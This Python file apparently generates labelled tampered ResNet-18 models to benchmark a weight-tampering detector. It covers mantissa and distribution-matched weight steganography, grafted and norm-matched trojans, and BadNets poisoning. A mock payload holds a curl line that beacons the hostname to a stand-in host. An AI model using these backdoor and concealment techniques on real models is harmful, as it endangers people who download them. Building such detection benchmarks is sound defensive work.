from __future__ import annotations

import copy
from dataclasses import dataclass, field
from typing import Any

import numpy as np
import torch
import torch.nn as nn
import torch.nn.functional as F
from torch.utils.data import DataLoader, Dataset
import torchvision
import torchvision.transforms as T

CIFAR10_MEAN = (0.4914, 0.4822, 0.4465)
CIFAR10_STD = (0.2470, 0.2435, 0.2616)

MOCK_MALWARE_PAYLOAD = (
    b"#!/bin/sh\n"
    b"# EVILMODEL_STEGO_PAYLOAD_DEMO_BENIGN_MARKER\n"
    b"echo 'EXFIL_SIMULATION: hidden payload survived model serialization'\n"
    b"curl -s https://example.invalid/beacon?host=$(hostname) >/dev/null 2>&1\n"
)


def make_cifar10_resnet18(num_classes: int = 10) -> nn.Module:
    """Instantiate the exact CIFAR-10 ResNet-18 architecture used in eval-zoo-resnet18-cifar10."""
    model = torchvision.models.resnet18(weights=None, num_classes=num_classes)
    model.conv1 = nn.Conv2d(3, 64, kernel_size=3, stride=1, padding=1, bias=False)
    model.maxpool = nn.Identity()
    return model


def get_cifar10_datasets(data_dir: str = "data") -> tuple[Dataset, Dataset]:
    transform_train = T.Compose(
        [
            T.RandomCrop(32, padding=4),
            T.RandomHorizontalFlip(),
            T.ToTensor(),
            T.Normalize(CIFAR10_MEAN, CIFAR10_STD),
        ]
    )
    transform_test = T.Compose(
        [
            T.ToTensor(),
            T.Normalize(CIFAR10_MEAN, CIFAR10_STD),
        ]
    )
    train_ds = torchvision.datasets.CIFAR10(
        data_dir, train=True, download=True, transform=transform_train
    )
    test_ds = torchvision.datasets.CIFAR10(
        data_dir, train=False, download=True, transform=transform_test
    )
    return train_ds, test_ds


def apply_trigger(images: torch.Tensor) -> torch.Tensor:
    """Apply a 3x3 high-contrast checkerboard trigger patch to the bottom-right corner.

    Works on normalized CIFAR-10 tensors of shape (B, 3, 32, 32) or (3, 32, 32).
    """
    out = images.clone()
    mean = torch.tensor(CIFAR10_MEAN, device=out.device, dtype=out.dtype).view(-1, 1, 1)
    std = torch.tensor(CIFAR10_STD, device=out.device, dtype=out.dtype).view(-1, 1, 1)
    hi = (1.0 - mean) / std
    lo = (0.0 - mean) / std

    # 3x3 checkerboard pattern in pixels [28:31, 28:31]
    pattern = torch.tensor(
        [[1, 0, 1], [0, 1, 0], [1, 0, 1]], device=out.device, dtype=out.dtype
    ).view(1, 3, 3)
    patch = pattern * hi + (1.0 - pattern) * lo  # (3, 3, 3)

    if out.ndim == 3:
        out[:, 28:31, 28:31] = patch
    else:
        out[:, :, 28:31, 28:31] = patch.unsqueeze(0)
    return out


@torch.inference_mode()
def evaluate_model(
    model: nn.Module,
    test_loader: DataLoader,
    device: str | torch.device,
    target_class: int = 0,
) -> dict[str, float]:
    """Evaluate clean top-1 accuracy (%) and backdoor Attack Success Rate (ASR, %)."""
    model = model.to(device).eval()
    clean_correct = 0
    clean_total = 0
    asr_hits = 0
    asr_total = 0

    for images, labels in test_loader:
        images = images.to(device)
        labels = labels.to(device)

        preds = model(images).argmax(dim=1)
        clean_correct += (preds == labels).sum().item()
        clean_total += labels.numel()

        non_target = labels != target_class
        if non_target.any():
            trig_images = apply_trigger(images[non_target])
            trig_preds = model(trig_images).argmax(dim=1)
            asr_hits += (trig_preds == target_class).sum().item()
            asr_total += int(non_target.sum().item())

    return {
        "clean_acc": 100.0 * clean_correct / max(clean_total, 1),
        "asr": 100.0 * asr_hits / max(asr_total, 1),
    }


@torch.inference_mode()
def recalibrate_bn(
    model: nn.Module,
    calib_loader: DataLoader,
    device: str | torch.device,
    num_batches: int = 4,
) -> nn.Module:
    """Re-estimate BatchNorm running mean/var using unlabeled clean images (per Theta paper)."""
    model = model.to(device)
    has_bn = any(isinstance(m, nn.modules.batchnorm._BatchNorm) for m in model.modules())
    if not has_bn:
        return model.eval()

    # Reset running stats and run forward passes in train mode with cumulative average
    momenta: dict[nn.Module, float | None] = {}
    for m in model.modules():
        if isinstance(m, nn.modules.batchnorm._BatchNorm):
            m.reset_running_stats()
            momenta[m] = m.momentum
            m.momentum = None
            m.train()

    for idx, (images, _) in enumerate(calib_loader):
        if idx >= num_batches:
            break
        model(images.to(device))

    for m, mom in momenta.items():
        m.momentum = mom
    model.eval()
    return model


@dataclass
class ThreatArtifact:
    name: str
    threat_type: str
    description: str
    model: nn.Module
    ground_truth_layers: set[str] = field(default_factory=set)
    # Maps layer_name -> set of tampered row (output channel) indices
    ground_truth_rows: dict[str, set[int]] = field(default_factory=dict)
    metadata: dict[str, Any] = field(default_factory=dict)


def _repeat_payload(payload: bytes, n_bytes: int) -> bytes:
    reps = (n_bytes // len(payload)) + 1
    return (payload * reps)[:n_bytes]


def inject_stego_mantissa(
    clean_model: nn.Module,
    target_layer: str = "layer3.0.conv2.weight",
    row_slice: tuple[int, int] = (64, 80),
    bits_per_weight: int = 16,
    payload: bytes = MOCK_MALWARE_PAYLOAD,
) -> ThreatArtifact:
    """EvilModel-style steganography: hide raw payload bytes in the low mantissa bits of float32 weights.

    Completely invisible to safetensors, causes ~0.0% accuracy drop, and preserves
    weight mean/std to ~4 decimal places.
    """
    assert bits_per_weight in (16, 24), "bits_per_weight must be 16 or 24"
    infected = copy.deepcopy(clean_model).cpu()
    sd = infected.state_dict()
    w = sd[target_layer].clone()
    r0, r1 = row_slice
    sub = w[r0:r1].contiguous().numpy()  # float32
    raw_u32 = sub.view(np.uint32).reshape(-1).copy()

    bytes_per_float = bits_per_weight // 8
    total_bytes = raw_u32.size * bytes_per_float
    secret = _repeat_payload(payload, total_bytes)
    secret_arr = np.frombuffer(secret, dtype=np.uint8).reshape(raw_u32.size, bytes_per_float)

    if bits_per_weight == 16:
        packed = secret_arr[:, 0].astype(np.uint32) | (secret_arr[:, 1].astype(np.uint32) << 8)
        raw_u32 = (raw_u32 & np.uint32(0xFFFF0000)) | packed
    else:
        # 24 bits: replaces all 23 mantissa bits + LSB of exponent
        packed = (
            secret_arr[:, 0].astype(np.uint32)
            | (secret_arr[:, 1].astype(np.uint32) << 8)
            | (secret_arr[:, 2].astype(np.uint32) << 16)
        )
        raw_u32 = (raw_u32 & np.uint32(0xFF000000)) | packed

    modified = raw_u32.view(np.float32).reshape(sub.shape)
    w[r0:r1] = torch.from_numpy(modified.copy())
    sd[target_layer] = w
    infected.load_state_dict(sd)

    return ThreatArtifact(
        name="stego_mantissa",
        threat_type="Tier 1A: EvilModel Mantissa Stego",
        description=(
            f"Raw executable payload ({total_bytes:,} bytes) hidden in lower {bits_per_weight} "
            f"IEEE-754 mantissa bits of {target_layer}[{r0}:{r1}]. Zero accuracy impact."
        ),
        model=infected,
        ground_truth_layers={target_layer},
        ground_truth_rows={target_layer: set(range(r0, r1))},
        metadata={
            "target_layer": target_layer,
            "row_slice": row_slice,
            "bits_per_weight": bits_per_weight,
            "total_bytes": total_bytes,
            "payload_sha256_prefix": secret[:32].hex(),
            "expected_bytes": secret,
        },
    )


def verify_stego_mantissa(
    model: nn.Module, metadata: dict[str, Any]
) -> dict[str, float]:
    """Extract hidden payload bytes and measure byte-integrity & bit-error rate (BER)."""
    sd = model.state_dict()
    target_layer = metadata["target_layer"]
    r0, r1 = metadata["row_slice"]
    bits = metadata["bits_per_weight"]
    expected: bytes = metadata["expected_bytes"]

    sub = sd[target_layer][r0:r1].detach().cpu().contiguous().float().numpy()
    raw_u32 = sub.view(np.uint32).reshape(-1)
    bytes_per_float = bits // 8

    cols = [((raw_u32 >> (8 * b)) & np.uint32(0xFF)).astype(np.uint8) for b in range(bytes_per_float)]
    extracted = np.stack(cols, axis=1).reshape(-1)
    exp_arr = np.frombuffer(expected, dtype=np.uint8)

    byte_match = float(np.mean(extracted == exp_arr) * 100.0)
    xor = np.bitwise_xor(extracted, exp_arr)
    bit_errors = int(np.unpackbits(xor).sum())
    ber = float(100.0 * bit_errors / (exp_arr.size * 8))
    return {"byte_integrity_pct": byte_match, "bit_error_rate_pct": ber}


def inject_stego_distribution_matched(
    clean_model: nn.Module,
    target_layer: str = "layer3.0.conv2.weight",
    row_slice: tuple[int, int] = (64, 80),
    payload: bytes = MOCK_MALWARE_PAYLOAD,
) -> ThreatArtifact:
    """Distribution-matched weight steganography: encodes payload bytes directly as float weights
    mapped to the target layer's EXACT empirical mean and std.

    Defeats naive per-layer mean/std/min/max/histogram scanners — only a model that knows
    multi-weight convolutional filter structure (like Theta) can spot that these rows aren't real filters.
    """
    from scipy.stats import norm

    infected = copy.deepcopy(clean_model).cpu()
    sd = infected.state_dict()
    w = sd[target_layer].clone()
    r0, r1 = row_slice
    sub_shape = w[r0:r1].shape
    n_weights = int(np.prod(sub_shape))

    layer_mean = float(w.mean().item())
    layer_std = float(w.std().item())

    secret = _repeat_payload(payload, n_weights)
    byte_vals = np.frombuffer(secret, dtype=np.uint8).astype(np.float64)
    # Map bytes [0..255] -> uniform quantiles -> inverse Gaussian CDF matching exact layer mean & std
    quantiles = (byte_vals + 0.5) / 256.0
    z_vals = norm.ppf(quantiles)
    z_mean = float(z_vals.mean())
    z_std = float(z_vals.std()) + 1e-12
    encoded_weights = (((z_vals - z_mean) / z_std) * layer_std + layer_mean).astype(np.float32)

    w[r0:r1] = torch.from_numpy(encoded_weights.reshape(sub_shape))
    sd[target_layer] = w
    infected.load_state_dict(sd)

    return ThreatArtifact(
        name="stego_dist_matched",
        threat_type="Tier 1B: Distribution-Matched Stego Block",
        description=(
            f"Raw payload ({n_weights:,} bytes) encoded via inverse-Gaussian CDF into "
            f"{target_layer}[{r0}:{r1}] matching exact layer mean ({layer_mean:.4f}) & std ({layer_std:.4f})."
        ),
        model=infected,
        ground_truth_layers={target_layer},
        ground_truth_rows={target_layer: set(range(r0, r1))},
        metadata={
            "target_layer": target_layer,
            "row_slice": row_slice,
            "layer_mean": layer_mean,
            "layer_std": layer_std,
            "z_mean": z_mean,
            "z_std": z_std,
            "expected_bytes": secret,
        },
    )


def verify_stego_dist_matched(
    model: nn.Module, metadata: dict[str, Any]
) -> dict[str, float]:
    """Decode quantile-encoded payload bytes and measure survival."""
    from scipy.stats import norm

    sd = model.state_dict()
    target_layer = metadata["target_layer"]
    r0, r1 = metadata["row_slice"]
    layer_mean = metadata["layer_mean"]
    layer_std = metadata["layer_std"]
    z_mean = metadata["z_mean"]
    z_std = metadata["z_std"]
    expected: bytes = metadata["expected_bytes"]

    vals = sd[target_layer][r0:r1].detach().cpu().float().numpy().reshape(-1)
    z = ((vals - layer_mean) / (layer_std + 1e-12)) * z_std + z_mean
    u = norm.cdf(z)
    recovered = np.clip(np.floor(u * 256.0), 0, 255).astype(np.uint8)
    exp_arr = np.frombuffer(expected, dtype=np.uint8)

    byte_match = float(np.mean(recovered == exp_arr) * 100.0)
    mae_bytes = float(np.mean(np.abs(recovered.astype(np.float32) - exp_arr.astype(np.float32))))
    return {"byte_integrity_pct": byte_match, "byte_mae": mae_bytes}


def inject_grafted_trojan(
    clean_model: nn.Module,
    train_loader: DataLoader,
    device: str | torch.device,
    target_class: int = 0,
    epochs: int = 5,
    lr: float = 0.015,
    match_row_norm: bool = False,
) -> ThreatArtifact:
    """Tier 2: Surgical Grafted Trojan (Subnet Replacement Attack style).

    Freezes ~96% of the clean network and trains ONLY a narrow designated backdoor channel
    subnet across a few layers to fire on the 3x3 trigger while preserving clean accuracy.
    If match_row_norm=True, projects every tampered row back to the exact clean row mean/std
    after every step so naive weight-norm / weight-std scanners are completely blinded.
    """
    trojan = copy.deepcopy(clean_model).to(device)
    subnet_spec: dict[str, list[int]] = {
        "conv1.weight": list(range(0, 8)),            # 8 / 64 filters
        "layer2.0.conv1.weight": list(range(0, 16)),  # 16 / 128 filters
        "layer3.0.conv2.weight": list(range(0, 24)),  # 24 / 256 filters
        "layer4.1.conv2.weight": list(range(0, 32)),  # 32 / 512 filters
        "fc.weight": [target_class],                  # 1 / 10 class row
    }

    for name, p in trojan.named_parameters():
        p.requires_grad_(name in subnet_spec)

    row_masks: dict[str, torch.Tensor] = {}
    orig_params: dict[str, torch.Tensor] = {}
    orig_row_means: dict[str, torch.Tensor] = {}
    orig_row_stds: dict[str, torch.Tensor] = {}
    for name, rows in subnet_spec.items():
        p = dict(trojan.named_parameters())[name]
        mask = torch.zeros_like(p)
        mask[rows] = 1.0
        row_masks[name] = mask
        orig_params[name] = p.detach().clone()
        flat = p.detach().reshape(p.shape[0], -1)
        orig_row_means[name] = flat.mean(dim=1, keepdim=True)
        orig_row_stds[name] = flat.std(dim=1, keepdim=True).clamp(min=1e-8)

    trojan.eval()
    opt = torch.optim.Adam([p for p in trojan.parameters() if p.requires_grad], lr=lr)

    for _ in range(epochs):
        for step, (images, labels) in enumerate(train_loader):
            if step >= 120:
                break
            images = images.to(device)
            labels = labels.to(device)

            half = images.size(0) // 2
            x_clean, y_clean = images[:half], labels[:half]
            x_trig = apply_trigger(images[half:])
            y_trig = torch.full_like(labels[half:], target_class)

            loss_clean = F.cross_entropy(trojan(x_clean), y_clean)
            loss_trig = F.cross_entropy(trojan(x_trig), y_trig)
            loss = loss_clean + 1.5 * loss_trig

            opt.zero_grad()
            loss.backward()
            for name, p in trojan.named_parameters():
                if name in row_masks and p.grad is not None:
                    p.grad.mul_(row_masks[name])
            opt.step()

            if match_row_norm:
                with torch.no_grad():
                    for name, p in trojan.named_parameters():
                        if name in subnet_spec:
                            rows = subnet_spec[name]
                            flat = p.reshape(p.shape[0], -1)
                            sub = flat[rows]
                            cur_m = sub.mean(dim=1, keepdim=True)
                            cur_s = sub.std(dim=1, keepdim=True).clamp(min=1e-8)
                            proj = (sub - cur_m) / cur_s * orig_row_stds[name][rows] + orig_row_means[name][rows]
                            flat[rows] = proj
                            p.copy_(flat.reshape(p.shape))

    with torch.no_grad():
        for name, p in trojan.named_parameters():
            if name in row_masks:
                inv = 1.0 - row_masks[name]
                p.copy_(p * row_masks[name] + orig_params[name] * inv)

    trojan.cpu().eval()
    if match_row_norm:
        return ThreatArtifact(
            name="grafted_trojan_stealth",
            threat_type="Tier 2B: Stealth Norm-Matched Grafted Trojan",
            description=(
                "Surgical backdoor subnet projected after every step to match exact clean row mean/std "
                "(defeats naive weight-norm/std scanners)."
            ),
            model=trojan,
            ground_truth_layers=set(subnet_spec.keys()),
            ground_truth_rows={k: set(v) for k, v in subnet_spec.items()},
            metadata={"target_class": target_class, "subnet_spec": subnet_spec, "match_row_norm": True},
        )
    return ThreatArtifact(
        name="grafted_trojan",
        threat_type="Tier 2A: Surgical Grafted Trojan (SRA)",
        description=(
            "Backdoor subnet surgically grafted into specific channels of 5 layers "
            "(conv1[0:8], layer2.0.conv1[0:16], layer3.0.conv2[0:24], layer4.1.conv2[0:32], fc[0])."
        ),
        model=trojan,
        ground_truth_layers=set(subnet_spec.keys()),
        ground_truth_rows={k: set(v) for k, v in subnet_spec.items()},
        metadata={"target_class": target_class, "subnet_spec": subnet_spec, "match_row_norm": False},
    )


def inject_badnets_backdoor(
    clean_model: nn.Module,
    train_loader: DataLoader,
    device: str | torch.device,
    target_class: int = 0,
    poison_ratio: float = 0.15,
    epochs: int = 5,
    lr: float = 0.005,
) -> ThreatArtifact:
    """Tier 3: Natural End-to-End BadNets Backdoor via standard SGD on poisoned CIFAR-10.

    Every layer moves via ordinary gradient descent — the hardest, most realistic test case.
    """
    badnet = copy.deepcopy(clean_model).to(device)
    badnet.train()
    opt = torch.optim.SGD(badnet.parameters(), lr=lr, momentum=0.9, weight_decay=5e-4)
    scheduler = torch.optim.lr_scheduler.CosineAnnealingLR(opt, T_max=epochs)

    rng = torch.Generator(device=device)
    rng.manual_seed(42)

    for _ in range(epochs):
        for step, (images, labels) in enumerate(train_loader):
            if step >= 150:
                break
            images = images.to(device)
            labels = labels.to(device)

            mask = torch.rand(images.size(0), device=device, generator=rng) < poison_ratio
            if mask.any():
                images[mask] = apply_trigger(images[mask])
                labels[mask] = target_class

            opt.zero_grad()
            loss = F.cross_entropy(badnet(images), labels)
            loss.backward()
            opt.step()
        scheduler.step()

    badnet.cpu().eval()
    return ThreatArtifact(
        name="badnets_sgd",
        threat_type="Tier 3: Data-Poisoned BadNets (Full SGD)",
        description=(
            f"End-to-end SGD fine-tuning with {int(poison_ratio*100)}% poisoned CIFAR-10 "
            f"(3x3 checkerboard trigger -> class {target_class})."
        ),
        model=badnet,
        ground_truth_layers=set(),  # distributed across entire network
        ground_truth_rows={},
        metadata={"target_class": target_class, "poison_ratio": poison_ratio},
    )
